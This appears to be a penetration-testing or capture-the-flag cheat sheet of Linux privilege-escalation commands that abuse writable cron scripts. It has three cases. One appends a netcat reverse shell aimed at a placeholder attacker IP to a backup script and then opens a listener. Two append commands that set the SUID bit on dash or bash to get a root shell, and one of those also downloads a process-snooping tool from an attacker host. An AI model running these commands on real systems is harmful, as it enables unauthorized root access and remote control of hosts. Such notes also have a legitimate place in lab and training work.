
#### Case 1
- [ ] `grep "CRON" /var/log/syslog`
- [ ] `cat /home/joe/.scripts/user_backups.sh`
- [ ] `ls -lah /home/joe/.scripts/user_backups.sh`
- [ ] `cd .scripts`
- [ ] `echo >> user_backups.sh`
- [ ] `echo "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc <ip-attacker> 1234 >/tmp/f" >> user_backups.sh`
- [ ] `cat user_backups.sh`
- [ ] `nc -lnvp 1234`

#### Case 2
- [ ] `ls -lah /etc/cron*`  
    -rw-r--r-- 1 root root 139 Dec 7 2021 archiver
- [ ] cat /etc/cron.hourly/archiver  
    #!/bin/sh  
    I wanted this to run more often so moved to it to my personal crontab so I could run it every minute  
    /var/archives/archive.sh
- [ ] `ls -ld /var/archives /var/archives/archive.sh`  
    drwxr-xr-x 1 root root 4096 Dec 7 2021 /var/archives  
    -rwxrwxrwx 1 root root 159 Nov 15 2021 /var/archives/archive.sh
- [ ] `echo "chmod u+s /bin/dash" >> /var/archives/archive.sh`
- [ ] `/bin/dash -p`

#### Case 3
- [ ] `curl http://<attacker-ip>:<port>/pspy64`
- [ ] `chmod +x pspy64`
- [ ] `./pspy64`
- [ ] `echo "chmod u+s /bin/bash" >> /var/www/clean.sh`
- [ ] `/bin/bash -p`